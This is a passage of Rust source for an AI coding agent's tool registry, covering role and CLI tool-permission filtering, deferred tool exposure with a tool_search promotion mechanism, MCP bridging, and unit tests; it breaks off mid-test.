/// CLI 侧在**边界处**用 [`merge_cli_selection`] 把它与角色策略**合流**，于是
/// 「prompt 工具段 / `request.tools` / 执行层纵深拒绝」三处**共用一个判定点**（[`Self::allows`]）——
/// 杜绝「prompt 看得见、请求调不动」或「请求能调、执行层不认」的三方不一致。
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct RolePolicy {
    /// 白名单（**空 = 全允许**，即无限制）。**组**语义。
    pub allow: std::collections::BTreeSet<String>,
    /// 黑名单（**优先于白名单**）。**组**语义。
    pub deny: std::collections::BTreeSet<String>,
    /// **CLI `-t/--tools`**：工具**名**白名单（`None` = 未给；`Some(空)` = 全禁）。
    pub cli_allow: Option<std::collections::BTreeSet<String>>,
    /// **CLI `-xt/--exclude-tools`**：工具**名**黑名单（**最后生效**；pi 同口径）。
    pub cli_deny: std::collections::BTreeSet<String>,
    /// **CLI `-nt/--no-tools`**：全禁（含 MCP 动态工具）。
    pub cli_no_tools: bool,
    /// **CLI `-nbt/--no-builtin-tools`**：禁 native 内置、**保留** MCP 动态工具
    /// （pi 同口径「保留扩展与自定义工具」——本仓无扩展机制，MCP 即外部工具）。
    pub cli_no_builtin: bool,
}

impl RolePolicy {
    /// 该工具名是否被本策略允许。
    ///
    /// **判定顺序**（#124 CLI-6 起；前四条 = CLI 面，末条 = 角色面，与 pi 的选择顺序对齐）：
    /// ① `-xt` 名字黑名单 —— **最后生效**（pi: "after all other selection options"）；
    /// ② `-nt` 全禁；
    /// ③ `-nbt` 禁内置（MCP 动态工具豁免）；
    /// ④ `-t` 名字白名单（`Some(空)` = 全禁）；
    /// ⑤ 角色策略（**组**语义）：`deny` 优先；`allow` 空 = 全放行；无组归属的工具不拦截。
    #[must_use]
    pub fn allows(&self, tool_name: &str) -> bool {
        if self.cli_deny.contains(tool_name) {
            return false;
        }
        if self.cli_no_tools {
            return false;
        }
        let group = group_of(tool_name);
        if self.cli_no_builtin && group != Some("mcp") {
            return false;
        }
        if let Some(allow) = &self.cli_allow
            && !allow.contains(tool_name)
        {
            return false;
        }
        let Some(g) = group else {
            return true;
        };
        if self.deny.contains(g) {
            return false;
        }
        self.allow.is_empty() || self.allow.contains(g)
    }
}

/// **#124 CLI-6**：CLI 工具面选择的**原样旗值**（解析层只解析名字；未知名字在**解析期**
/// fail-loud，判定用 [`cli_name_known`]）。
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct CliToolSelection {
    /// `-t/--tools <csv>`：`None` = 未给；`Some` = 名字白名单（**替换**缺省选择）。
    pub tools: Option<std::collections::BTreeSet<String>>,
    /// `-xt/--exclude-tools <csv>`。
    pub exclude: std::collections::BTreeSet<String>,
    /// `-nt/--no-tools`。
    pub no_tools: bool,
    /// `-nbt/--no-builtin-tools`。
    pub no_builtin: bool,
}

impl CliToolSelection {
    /// 四旗**全未给**（⇒ 与角色策略合流时保持 `None`，**零行为变化**）。
    #[must_use]
    pub fn is_default(&self) -> bool {
        self.tools.is_none() && self.exclude.is_empty() && !self.no_tools && !self.no_builtin
    }
}

/// 把 CLI 工具面选择**合流**进角色策略（#124 CLI-6）——**交集**语义：
/// 角色策略与 CLI 选择**都**放行才放行（逐条叠加，见 [`RolePolicy::allows`] 的判定顺序）。
///
/// 两者皆缺省 ⇒ `None`（**零行为变化**：无策略即不追加过滤）。
#[must_use]
pub fn merge_cli_selection(
    base: Option<&RolePolicy>,
    sel: &CliToolSelection,
) -> Option<RolePolicy> {
    if base.is_none() && sel.is_default() {
        return None;
    }
    let mut p = base.cloned().unwrap_or_default();
    p.cli_allow = sel.tools.clone();
    p.cli_deny = sel.exclude.clone();
    p.cli_no_tools = sel.no_tools;
    p.cli_no_builtin = sel.no_builtin;
    Some(p)
}

/// `-t` / `-xt` 上的名字是否为**已知工具**（native 名，或 `mcp_` 前缀的动态组）。
///
/// 未知名字必须 **fail-loud**：静默忽略 = 用户以为限制住了工具，其实**一点没限制**。
#[must_use]
pub fn cli_name_known(name: &str) -> bool {
    group_of(name).is_some()
}

/// 可用集（**唯一函数**）：prompt 工具定义段与模型 `request.tools` 共用同一输出——
/// 杜绝「prompt 看得见、请求调不动」的言行不一（#115 / 业主 2026 裁定 2）。
///
/// 过滤顺序：net 禁用（`is_net_tool`）→ 角色策略（[`RolePolicy`]）。
#[must_use]
pub fn active_tool_defs(
    defs: Vec<ToolDef>,
    net: &NetConfig,
    role: Option<&RolePolicy>,
    mode: Option<&crate::session::model::SessionMode>,
) -> Vec<ToolDef> {
    defs.into_iter()
        .filter(|d| net.enabled || !net_tools::is_net_tool(d.name.as_str()))
        .filter(|d| role.is_none_or(|p| p.allows(d.name.as_str())))
        // ADR-043 请求面同源裁减：plan 模式下非只读组不进可用集（prompt 工具段
        // 与 `request.tools` 同一函数 ⇒ 三方一致，杜绝「看得见调不动」）。
        // ADR-044 M2-B：bash 例外——工具本体保留（模型可见可调，只读命令放行；
        // 写命令由执行面围栏 fail-loud 拒绝并给原因）。
        .filter(|d| {
            mode.is_none_or(|m| {
                *m != crate::session::model::SessionMode::Plan
                    || d.name == "bash"
                    || group_of(&d.name).is_none_or(is_readonly_group)
            })
        })
        .collect()
}

/// 按名称索引的注册表视图（T12 查工具用；构建即校验全表工具齐全且无重名）。
pub struct Registry {
    defs: std::sync::RwLock<BTreeMap<String, ToolDef>>,
    /// MCP 桥接池（#108-T2：None=未桥接——`mcp_` 前缀诚实拒）。
    mcp: Option<std::sync::Arc<crate::mcp::McpPool>>,
    /// #174：deferred 工具索引（不进 prompt；`tool_search` 命中后 promote）。
    /// 内部可变性（Mutex）——`tool_search` 在 `&Registry` 上 mutate（agent 循环分发面）。
    deferred: std::sync::Mutex<BTreeMap<String, DeferredEntry>>,
    /// #174：promote 记录（`tool_name -> 来源`；AC-3 journal 来源标注的数据面）。
    promoted: std::sync::Mutex<BTreeMap<String, String>>,
}

impl Registry {
    /// 构建：`tool_defs()` 全量注册；重名不可能（字面量），但保留防线。
    pub fn build() -> Self {
        Self {
            defs: std::sync::RwLock::new(Self::native_defs()),
            mcp: None,
            deferred: std::sync::Mutex::new(BTreeMap::new()),
            promoted: std::sync::Mutex::new(BTreeMap::new()),
        }
    }

    /// #174：按暴露配置构建（`tools.exposure`）——Deferred 档工具移入索引，
    /// Disabled 档不注册不索引；`tool_search` 始终注册（治理入口）。
    ///
    /// 返回被降档/禁用工具名清单（诊断/测试用）。
    pub fn build_with_exposure(config: &crate::exposure::ExposureConfig) -> Self {
        let mut this = Self::build();
        this.apply_exposure(config);
        this
    }

    /// #174：就地应用暴露配置（`build_with_exposure` 的内核——供 MCP 桥接后二次应用）。
    pub fn apply_exposure(&mut self, config: &crate::exposure::ExposureConfig) {
        let names: Vec<String> = self
            .defs
            .write()
            .unwrap_or_else(|e| e.into_inner())
            .keys()
            .cloned()
            .collect();
        for name in names {
            match config.exposure_of(&name) {
                crate::exposure::Exposure::Full => {}
                crate::exposure::Exposure::Deferred => {
                    let d = self
                        .defs
                        .write()
                        .unwrap_or_else(|e| e.into_inner())
                        .remove(&name);
                    if let Some(d) = d {
                        self.deferred
                            .lock()
                            .unwrap_or_else(|e| e.into_inner())
                            .insert(
                                name.clone(),
                                DeferredEntry {
                                    name,
                                    description: d.description,
                                    parameters_schema: d.parameters_schema,
                                },
                            );
                    }
                }
                crate::exposure::Exposure::Disabled => {
                    self.defs
                        .write()
                        .unwrap_or_else(|e| e.into_inner())
                        .remove(&name);
                }
            }
        }
    }

    /// #174：deferred 索引快照（`tool_search` 数据源）。
    #[must_use]
    pub fn deferred_index(&self) -> Vec<DeferredEntry> {
        self.deferred
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .values()
            .cloned()
            .collect()
    }

    /// #174：`tool_search` 检索 + 命中 promote（AC-2/AC-3）。
    ///
    /// 命中工具定义回注 `defs`（下一轮 `request.tools` 即含）；返回给模型的文本 =
    /// 命中清单 + 「已加载，可直接调用」。
    ///
    /// S1：单次最多 promote [`crate::exposure::MAX_SEARCH_HITS`] 条——避免一次宽泛
    /// 检索把工具段拉回原点（288 工具默认 deferred 的治理效果会被一次 `tool_search`
    /// 全部抵消）；被截断时尾部追加一行提示要求缩小关键词。
    #[must_use]
    pub fn tool_search(&self, query: &str) -> String {
        let index = self.deferred_index();
        let hits = crate::exposure::search_index(&index, query);
        if hits.is_empty() {
            let n = index.len();
            return crate::i18n::Key::ExpSearchNoHit
                .render(crate::i18n::Lang::Zh, &[query, &n.to_string()]);
        }
        let shown = hits.len().min(crate::exposure::MAX_SEARCH_HITS);
        let mut lines = Vec::new();
        for h in &hits[..shown] {
            if self.promote(&h.name) {
                lines.push(
                    crate::i18n::Key::ExpSearchHitLoaded
                        .render(crate::i18n::Lang::Zh, &[&h.name, &h.description]),
                );
            } else {
                lines.push(
                    crate::i18n::Key::ExpSearchHitAlready
                        .render(crate::i18n::Lang::Zh, &[&h.name, &h.description]),
                );
            }
        }
        if hits.len() > shown {
            lines.push(crate::i18n::Key::ExpSearchHitTruncated.render(
                crate::i18n::Lang::Zh,
                &[&hits.len().to_string(), &shown.to_string()],
            ));
        }
        lines.join("\n")
    }

    /// #174：deferred → 注册（幂等；返回是否发生实际注入）。
    pub fn promote(&self, name: &str) -> bool {
        let entry = self
            .deferred
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .remove(name);
        if let Some(entry) = entry {
            self.defs.write().unwrap_or_else(|e| e.into_inner()).insert(
                name.to_string(),
                ToolDef {
                    name: entry.name.clone(),
                    description: entry.description,
                    parameters_schema: entry.parameters_schema,
                },
            );
            self.promoted
                .lock()
                .unwrap_or_else(|e| e.into_inner())
                .insert(entry.name, "tool_search:deferred".to_string());
            true
        } else {
            false
        }
    }

    /// #174：promote 记录（journal 来源标注 / 测试断言面）。
    #[must_use]
    pub fn promoted(&self) -> BTreeMap<String, String> {
        self.promoted
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .clone()
    }

    /// #174：`tool_search` 的 ToolDef（装配/请求面注册——deferred 存在时才有意义，
    /// 但恒注册无害：模型多一个自查入口；描述内联 deferred 计数由 defs() 消费方附加?不——
    /// 描述静态，动态计数在 prompt 组装器的工具段统计行,不在此）。
    #[must_use]
    pub fn tool_search_def() -> ToolDef {
        ToolDef {
            name: "tool_search".to_string(),
            description: "Search for additional deferred tools (not currently loaded in this session) by name or description keywords; matched tools are loaded and become callable immediately. Use this when you need a capability that is not in your current tool list.".to_string(),
            parameters_schema: serde_json::json!({
                "type": "object",
                "properties": { "query": { "type": "string", "description": "keywords to search tool names/descriptions" } },
                "required": ["query"]
            }),
        }
    }

    /// MCP 桥接构建（#108-T2）：native 先入；`mcp_` 前缀与 native **结构性隔离**
    /// （前缀即防撞）；防御线：真撞名则拒注册该项+警告（其余照常——S4）。
    ///
    /// # Panics
    /// native 工具重名/缺失（字面量防线，同 `build`）。
    pub fn build_with_mcp(
        pool: std::sync::Arc<crate::mcp::McpPool>,
    ) -> (Self, Vec<crate::mcp::McpWarning>) {
        let mut warnings = Vec::new();
        let mut defs = Self::native_defs();
        for d in pool.tool_defs() {
            let n = d.name.clone();
            if defs.insert(n.clone(), d).is_some() {
                warnings.push(crate::mcp::McpWarning::NativeConflict { name: n });
            }
        }
        (
            Self {
                defs: std::sync::RwLock::new(defs),
                mcp: Some(pool),
                deferred: std::sync::Mutex::new(BTreeMap::new()),
                promoted: std::sync::Mutex::new(BTreeMap::new()),
            },
            warnings,
        )
    }

    fn native_defs() -> BTreeMap<String, ToolDef> {
        // (未变;RwLock 在构造点包)
        let defs: BTreeMap<String, ToolDef> = tool_defs()
            .into_iter()
            .map(|d| (d.name.clone(), d))
            .collect();
        assert_eq!(defs.len(), tool_names().len(), "工具定义重名/缺失");
        defs
    }

    /// 字典序全量 ToolDef（T4 指令装配直接消费）。
    pub fn defs(&self) -> Vec<ToolDef> {
        self.defs
            .read()
            .unwrap_or_else(|e| e.into_inner())
            .values()
            .cloned()
            .collect()
    }

    /// 按 name 取定义。
    pub fn get(&self, name: &str) -> Option<ToolDef> {
        self.defs
            .read()
            .unwrap_or_else(|e| e.into_inner())
            .get(name)
            .cloned()
    }

    /// 分发执行：`mcp_` 前缀走桥接池（#108-T2），其余转发原生 `execute`。
    ///
    /// ★ `tool_search` **不经此**：它要 mutate 注册表（promote），由 agent 循环在
    ///   `&mut Registry` 上直调 [`Self::tool_search`]（run.rs 分发处拦截——见 #174）。
    pub fn execute(
        &self,
        name: &str,
        args: &serde_json::Value,
        ctx: &ToolContext,
    ) -> Result<ToolOutput, ToolError> {
        if name.starts_with("mcp_") {
            let Some(pool) = &self.mcp else {
                return Err(ToolError::new(
                    ToolErrorCode::InvalidParams,
                    ToolErrorKind::McpNotBridged {
                        name: name.to_string(),
                    },
                ));
            };
            if !pool.has(name) {
                return Err(ToolError::new(
                    ToolErrorCode::InvalidParams,
                    ToolErrorKind::McpToolNotRegistered {
                        name: name.to_string(),
                    },
                ));
            }
            return pool
                .call(name, args)
                .map(ToolOutput::from)
                // S8 / ADR-097：MCP 与 native **同一个出口**（外来内容一视同仁）。
                // S9：MCP 输出的注入命中同样留痕（外来内容一视同仁的第二半）。
                .map(|o| {
                    let (out, oc) =
                        crate::tools::injection::finalize_tool_output(o, ctx.lang, name, args);
                    note_injection(ctx, name, args, &oc);
                    out
                })
                .map_err(|e| {
                    // 外来体：MCP 错误已整链结构化（T4-A），这里取 zh 面（journal/机器可读面）。
                    ToolError::new(ToolErrorCode::McpFailed, ForeignMessage(e.to_string()))
                });
        }
        execute(name, args, ctx)
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::tools::approval::{AllowAllGate, DenyBashGate};

    /// #174 T1：exposure 分档——deferred 移出 prompt 面、disabled 双面皆无、full 缺省。
    #[test]
    fn exposure_split_promotes_and_disables() {
        let cfg = crate::exposure::ExposureConfig::from_json(&serde_json::json!({
            "fetch": "deferred",
            "web": "disabled"
        }))
        .expect("合法配置");
        let r = Registry::build_with_exposure(&cfg);
        // fetch 不在注入面，进索引。
        assert!(r.get("fetch").is_none());
        assert_eq!(r.deferred_index().len(), 1);
        assert_eq!(r.deferred_index()[0].name, "fetch");
        // web 双面皆无。
        assert!(r.get("web").is_none());
        assert!(!r.deferred_index().iter().any(|e| e.name == "web"));
        // 其余（bash 等）全量。
        assert!(r.get("bash").is_some());
    }

    /// #174 T2/AC-2/AC-3：tool_search 检索命中 ⇒ promote ⇒ get 可见 + 记录来源。
    #[test]
    fn tool_search_hit_promotes_tool() {
        let cfg =
            crate::exposure::ExposureConfig::from_json(&serde_json::json!({"fetch": "deferred"}))
                .unwrap();
        let r = Registry::build_with_exposure(&cfg);
        // 无命中路径。
        let miss = r.tool_search("zzz-not-exist");
        assert!(miss.contains("未检索到"), "{miss}");
        // 命中（大小写不敏感子串）。
        let hit = r.tool_search("FETCH");
        assert!(hit.contains("已加载"), "{hit}");
        // promote 生效：回到注入面 + 索引清空 + 来源记录。
        assert!(r.get("fetch").is_some(), "promote 后应可 get");
        assert!(r.deferred_index().is_empty());
        assert_eq!(
            r.promoted().get("fetch").map(String::as_str),
            Some("tool_search:deferred")
        );
        // 幂等：重复 promote ⇒ false（索引已空）；重复检索走无命中文案（诚实）。
        assert!(!r.promote("fetch"));
        assert!(r.tool_search("fetch").contains("未检索到"));
    }

    /// 评审 M-B2：promote 回注**不丢 schema**——deferred 降档时保留入参 schema，
    /// promote 后 `parameters_schema` 与原定义一致（空对象回注会使模型无法构造合法调用）。
    #[test]
    fn promote_preserves_parameters_schema() {
        let native = Registry::build()
            .get("fetch")
            .expect("native fetch")
            .clone();
        let cfg =
            crate::exposure::ExposureConfig::from_json(&serde_json::json!({"fetch": "deferred"}))
                .expect("deferred 档合法");
        let r = Registry::build_with_exposure(&cfg);
        assert!(r.tool_search("fetch").contains("已加载"));
        let re = r.get("fetch").expect("promote 后应可 get").clone();
        assert_eq!(
            re.parameters_schema, native.parameters_schema,
            "回注 schema 必须与原定义一致"
        );
    }

    /// S1：`tool_search` 单次命中上限 `MAX_SEARCH_HITS`——命中超出时只加载前 12 条
    /// 并在尾部提示缩小关键词（防止一次宽泛检索把工具段拉回原点）。
    ///
    /// #223 M3：fixture 是 `#!/bin/sh` 脚本 + chmod 0755 ⇒ 仅 Unix。
    #[cfg(unix)]
    #[test]
    fn s1_tool_search_caps_hits_per_call() {
        // 构造**超过上限**的命中面：native 工具数量少且 `"the"` 只命中数条，
        // 无法产生截断；因此必须用 MCP 桩（20 个同词工具）才能走到截断分支。
        // ★ 这条测试原先用 native 工具构造，前提不成立（命中 5 < 12），
        //   截断分支长期未被执行——条件断言 `if loaded == 12` 掩盖了这个空洞。
        use crate::mcp::{McpPool, McpServerSpec};
        use std::os::unix::fs::PermissionsExt;
        let dir = tempfile::tempdir().expect("tmpdir");
        let script = dir.path().join("fake.sh");
        // 20 个工具，名字都含 `probe` ⇒ 检索 `probe` 命中 20 条 > 12。
        let tools: String = (0..20)
            .map(|i| format!("{{\"name\":\"probe_{i}\",\"description\":\"probe tool {i}\"}}"))
            .collect::<Vec<_>>()
            .join(",");
        let src = format!(
            "#!/bin/sh\nwhile IFS= read -r line; do\n  id=$(printf '%s' \"$line\" | sed -n 's/.*\"id\":\\([0-9][0-9]*\\).*/\\1/p')\n  case \"$line\" in\n    *'\"tools/list\"'*) printf '{{\"jsonrpc\":\"2.0\",\"id\":%s,\"result\":{{\"tools\":[{tools}]}}}}\\n' \"$id\" ;;\n    *'\"initialize\"'*) printf '{{\"jsonrpc\":\"2.0\",\"id\":%s,\"result\":{{\"serverInfo\":{{\"name\":\"fake\"}}}}}}\\n' \"$id\" ;;\n    *) : ;;\n  esac\ndone\n"
        );
        std::fs::write(&script, src).expect("写 fixture");
        std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o755)).expect("chmod");
        let (pool, _w) = McpPool::spawn_all(&[McpServerSpec {
            name: "srv".into(),
            path: script.to_string_lossy().into_owned(),
            args: vec![],
        }])
        .expect("连接");
        let pool = std::sync::Arc::new(pool);
        // `build_with_mcp` 只做桥接、**不**套暴露配置；须显式 `apply_exposure`，
        // 才能按缺省档位（`mcp_` 前缀 ⇒ deferred）把 20 个桩工具移入索引。
        let (mut r, _w2) = Registry::build_with_mcp(pool);
        r.apply_exposure(&crate::exposure::ExposureConfig::new());
        let before = r.deferred_index().len();
        assert!(
            before > crate::exposure::MAX_SEARCH_HITS,
            "deferred 条目须超过上限，测试才有意义（实际 {before}）"
        );
        let out = r.tool_search("probe");
        let loaded = out.matches("已加载").count();
        assert_eq!(
            loaded,
            crate::exposure::MAX_SEARCH_HITS,
            "20 条命中须被截断到 {}：{out}",
            crate::exposure::MAX_SEARCH_HITS
        );
        assert!(
            out.contains("仅加载前 12 条"),
            "命中超出上限时须提示缩小关键词：{out}"
        );
    }

    /// 评审 M-B3：Disabled 档**执行面也无**——registry.get 返回 None，分发层不可能调起。
    #[test]
    fn disabled_tool_absent_from_execution_face() {
        let cfg =
            crate::exposure::ExposureConfig::from_json(&serde_json::json!({"fetch": "disabled"}))
                .expect("disabled 档合法");
        let r = Registry::build_with_exposure(&cfg);
        assert!(
            r.get("fetch").is_none(),
            "Disabled 工具不得存在于注册表（注入面与执行面同源）"
        );
    }

    /// #174：空配置零变化（AC-5）——build_with_exposure(空) == build()。
    #[test]
    fn empty_exposure_is_noop() {
        let a = Registry::build();
        let b = Registry::build_with_exposure(&crate::exposure::ExposureConfig::new());
        assert_eq!(a.defs().len(), b.defs().len());
        assert_eq!(
            a.defs().iter().map(|d| d.name.clone()).collect::<Vec<_>>(),
            b.defs().iter().map(|d| d.name.clone()).collect::<Vec<_>>()
        );
    }

    /// #174：MCP wire 名统一面——`mcp_<server>_<tool>` 同样可设 deferred。
    #[test]
    fn mcp_wire_name_uniform_exposure() {
        // 无真 MCP server ⇒ 用配置面直接验证解析（池级端到端归 e2e）。
        let cfg = crate::exposure::ExposureConfig::from_json(&serde_json::json!({
            "mcp_weather_lookup": "deferred"
        }))
        .unwrap();
        assert_eq!(
            cfg.exposure_of("mcp_weather_lookup"),
            crate::exposure::Exposure::Deferred
        );
        assert_eq!(cfg.exposure_of("bash"), crate::exposure::Exposure::Full);
        // tool_search_def 形状守卫（AC-2 入口存在且 schema 带 query 必填）。
        let d = Registry::tool_search_def();
        assert_eq!(d.name, "tool_search");
        assert!(d.parameters_schema["properties"]["query"]["type"] == "string");
    }

    fn fixture() -> (tempfile::TempDir, PathSandbox) {
        let d = tempfile::tempdir().expect("tmpdir");
        let s = PathSandbox::new(d.path()).expect("沙箱");
        (d, s)
    }

    fn ctx<'a>(
        s: &'a PathSandbox,
        gate: &'a dyn ApprovalGate,
        cfg: &'a BashConfig,
    ) -> ToolContext<'a> {
        ToolContext::new(s, gate, cfg, &net_tools::NET_OFF)
    }

    /// 工具定义：名称/字典序/形状齐全（裁定 #9；**不写死个数**——表是唯一真源）。
    #[test]
    fn tool_defs_sorted_and_complete() {
        let defs = tool_defs();
        // 无计数耦合：以工具表为真源（#101-T1 教训：硬编码 8 被扩容打破）。
        assert_eq!(defs.len(), tool_names().len());
        let names: Vec<&str> = defs.iter().map(|d| d.name.as_str()).collect();
        assert_eq!(names, tool_names());
        let mut sorted = names.clone();
        sorted.sort_unstable();
        assert_eq!(names, sorted, "必须字典序");
        for d in &defs {
            assert!(!d.description.is_empty(), "{} 缺描述", d.name);
            assert_eq!(d.parameters_schema["type"], "object");
            assert!(
                d.parameters_schema["required"].is_array(),
                "{} 缺 required",
                d.name
            );
        }
    }

    /// Registry：构建/取用/字典序 defs。
    #[test]
    fn registry_index_and_defs() {
        let r = Registry::build();
        assert_eq!(r.defs().len(), tool_names().len());
        assert!(r.get("fs_read").is_some());
        assert!(r.get("nope").is_none());
        let names: Vec<String> = r.defs().iter().map(|d| d.name.clone()).collect();
        let mut sorted = names.clone();
        sorted.sort_unstable();
        assert_eq!(names, sorted);
    }

    /// TC-AC5-1（分发层）：fs_write → fs_read 经 execute 全链路。
    #[test]
    fn tc_ac5_1_dispatch_roundtrip() {
        let (d, s) = fixture();
        let cfg = BashConfig::default();
        let gate = AllowAllGate;
        let c = ctx(&s, &gate, &cfg);
        execute(
            "fs_write",
            &serde_json::json!({"path": "x/y.txt", "content": "分发回路"}),
            &c,
        )
        .expect("写入");
        let out = execute("fs_read", &serde_json::json!({"path": "x/y.txt"}), &c).expect("读取");
        assert_eq!(out.text, "分发回路");
        assert!(d.path().join("x/y.txt").is_file());
    }

    /// TC-AC5-1（分发层）：bash 经 execute + AllowAll 执行。
    #[test]
    fn tc_ac5_1_dispatch_bash() {
        let (_d, s) = fixture();
        let cfg = BashConfig::default();
        let gate = AllowAllGate;
        let out = execute(
            "bash",
            &serde_json::json!({"command": "echo dispatch-ok"}),
            &ctx(&s, &gate, &cfg),
        )
        .expect("应执行");
        assert!(out.text.contains("dispatch-ok"), "{out}");
    }

    /// 未知工具 ⇒ InvalidParams + 可用清单。
    #[test]
    fn unknown_tool_is_actionable() {
        let (_d, s) = fixture();
        let cfg = BashConfig::default();
        let err = execute(
            "rm_rf",
            &serde_json::json!({}),
            &ctx(&s, &DenyBashGate, &cfg),
        )
        .expect_err("未知工具");
        assert_eq!(err.code, ToolErrorCode::InvalidParams);
        assert!(
            err.message
                .message(crate::i18n::Lang::Zh)
                .contains("fs_read"),
            "{err}"
        );
    }

    /// 默认上下文 = DenyBash（fail-closed，裁定 #5）：bash 被拒，fs 不受影响。
    #[test]
    fn default_gate_is_fail_closed() {
        let (_d, s) = fixture();
        let cfg = BashConfig::default();
        let c = ToolContext::with_default_gate(&s, &cfg); // net 默认禁用（NET_OFF）
        let err =
            execute("bash", &serde_json::json!({"command": "echo hi"}), &c).expect_err("默认必拒");
        assert_eq!(err.code, ToolErrorCode::BashDenied);
        let out = execute(
            "fs_write",
            &serde_json::json!({"path": "ok.txt", "content": "fs 无需审批"}),
            &c,
        )
        .expect("fs 不受审批影响");
        assert!(out.text.contains("已写入"), "{out}");
    }

    /// 参数坏形状经分发 ⇒ InvalidParams（含工具名与形状提示）。
    #[test]
    fn bad_params_report_tool_and_shape() {
        let (_d, s) = fixture();
        let cfg = BashConfig::default();
        let err = execute(
            "fs_read",
            &serde_json::json!({"p": 1}),
            &ctx(&s, &DenyBashGate, &cfg),
        )
        .expect_err("坏参数");
        assert_eq!(err.code, ToolErrorCode::InvalidParams);
        assert!(
            err.message
                .message(crate::i18n::Lang::Zh)
                .contains("fs_read"),
            "{err}"
        );
    }

    /// 分发全通路：其余 5 工具（fs_edit/fs_list/search_*）经 execute 直达实现。
    #[test]
    fn dispatch_covers_remaining_tools() {
        let (_d, s) = fixture();
        let cfg = BashConfig::default();
        let gate = AllowAllGate;
        let c = ctx(&s, &gate, &cfg);
        execute(
            "fs_write",
            &serde_json::json!({"path": "a.rs", "content": "fn main() {}\nlet z = 1;\n"}),
            &c,
        )
        .expect("写");
        let out = execute(
            "fs_edit",
            &serde_json::json!({"path": "a.rs", "old_text": "let z", "new_text": "let y"}),
            &c,
        )
        .expect("edit");
        assert!(out.text.contains("已替换"), "{out}");
        let out = execute("fs_list", &serde_json::json!({"path": "."}), &c).expect("list");
        assert!(out.text.contains("a.rs"), "{out}");
        let out = execute(
            "search_grep",
            &serde_json::json!({"path": ".", "pattern": "main"}),
            &c,
        )
        .expect("grep");
        assert!(out.text.contains("a.rs:1"), "{out}");
        let out = execute(
            "search_find",
            &serde_json::json!({"path": ".", "pattern": "*.rs"}),
            &c,
        )
        .expect("find");
        assert!(out.text.contains("a.rs"), "{out}");
        let out = execute(
            "search_glob",
            &serde_json::json!({"path": ".", "pattern": "**/*.rs"}),
            &c,
        )
        .expect("glob");
        assert!(out.text.contains("a.rs"), "{out}");
    }

    /// ADR-032 D7：统一 cap 派发层接线——grep 单行 300KB（此前无 cap 的真实缺口）
    /// 经 `execute` 返回后必被截到 `TOOL_OUTPUT_LIMIT` + 尾注。
    #[test]
    fn d7_dispatch_caps_previously_uncapped_grep() {
        use crate::tools::TOOL_OUTPUT_LIMIT;
        let (_d, s) = fixture();
        let cfg = BashConfig::default();
        let gate = AllowAllGate;
        let c = ctx(&s, &gate, &cfg);
        // 单行 300KB：grep 自身只限 200 条（RESULTS_LIMIT），不限行长——统一 cap 前可全量直通。
        let huge = format!("hit{}", "x".repeat(300 * 1024));
        std::fs::write(s.root().join("huge.txt"), &huge).expect("写");
        let out = execute(
            "search_grep",
            &serde_json::json!({"path": ".", "pattern": "hit"}),
            &c,
        )
        .expect("grep");
        assert!(
            out.text.contains("工具输出已统一截断"),
            "必须带统一截断尾注：{}",
            &out.text[..64]
        );
        assert!(
            out.text.len() <= TOOL_OUTPUT_LIMIT + 64,
            "截断后必须 ≤ LIMIT+尾注：{}",
            out.text.len()
        );
        assert!(out.text.contains(":1:hit"), "截断保留头部");
    }

    /// #108-T8 波16b：余下分发臂——fs_read/fetch/web（NET_OFF 快败即覆盖臂）+ 未知工具 fail-closed。
    #[test]
    fn t8_execute_remaining_arms() {
        let (_d, s) = fixture();
        let cfg = BashConfig::default();
        let gate = AllowAllGate;
        let c = ctx(&s, &gate, &cfg);
        std::fs::write(s.root().join("r.txt"), "hello t8\n").expect("写");
        let out = execute("fs_read", &serde_json::json!({"path": "r.txt"}), &c).expect("read");
        assert!(out.text.contains("hello t8"), "{out}");
        // NET_OFF ⇒ fetch/web 臂执行后诚实失败（离线确定性）。
        let e = execute(
            "fetch",
            &serde_json::json!({"url": "https://offline.invalid/x"}),
            &c,
        )
        .expect_err("NET_OFF 拒外发");
        assert!(format!("{e}").contains("工具错误"), "Display 可读：{e}");
        let e =
            execute("web", &serde_json::json!({"query": "t8"}), &c).expect_err("NET_OFF 拒外发");
        assert!(format!("{e}").contains("工具错误"), "{e}");
        // 未知工具 ⇒ InvalidParams fail-closed（ToolError::new + Display）。
        let e = execute("nope_tool", &serde_json::json!({}), &c).expect_err("未知工具拒");
        assert!(
            format!("{e}").contains("未知") || format!("{e}").contains("nope"),
            "{e}"
        );
    }

    /// Registry::execute 转发分发入口（T12 消费形状）。
    #[test]
    fn registry_execute_forwards() {
        let (_d, s) = fixture();
        let cfg = BashConfig::default();
        let gate = AllowAllGate;
        let c = ctx(&s, &gate, &cfg);
        let r = Registry::build();
        let out = r
            .execute(
                "fs_write",
                &serde_json::json!({"path": "r.txt", "content": "ok"}),
                &c,
            )
            .expect("写入");
        assert!(out.text.contains("已写入"), "{out}");
    }

    /// #115 TC-AC1-1：单一真源——名字/schema/分发/组归属四者由表派生且一致。
    #[test]
    fn t115_ac1_table_is_single_source_of_truth() {
        let names = tool_names();
        assert_eq!(names.len(), TOOL_TABLE.len());
        let defs = tool_defs();
        assert_eq!(defs.len(), names.len());
        let (_d, s) = fixture();
        let cfg = BashConfig::default();
        let gate = AllowAllGate;
        let c = ctx(&s, &gate, &cfg);
        for t in TOOL_TABLE {
            let schema = (t.schema)();
            assert_eq!(schema["type"], "object", "{} schema 形状", t.name);
            assert!(
                TOOL_GROUP_NAMES.contains(&t.group),
                "{} 组未登记：{}",
                t.name,
                t.group
            );
            assert_eq!(group_of(t.name), Some(t.group), "{} 组归属", t.name);
            assert!(
                defs.iter().any(|d| d.name == t.name),
                "{} 缺 ToolDef",
                t.name
            );
            // 分发可达（仅未登记工具才报「未知工具」）。
            let args = match t.name {
                "bash" | "bash_bg" => serde_json::json!({"command": "true"}),
                "fetch" => serde_json::json!({"url": "https://offline.invalid/x"}),
                "web" => serde_json::json!({"query": "q"}),
                "fs_list" | "fs_read" => serde_json::json!({"path": "."}),
                "fs_write" => serde_json::json!({"path": "t.txt", "content": "x"}),
                "fs_edit" => {
                    serde_json::json!({"path": "t.txt", "old_text": "x", "new_text": "y"})
                }
                "search_grep" => serde_json::json!({"path": ".", "pattern": "x"}),
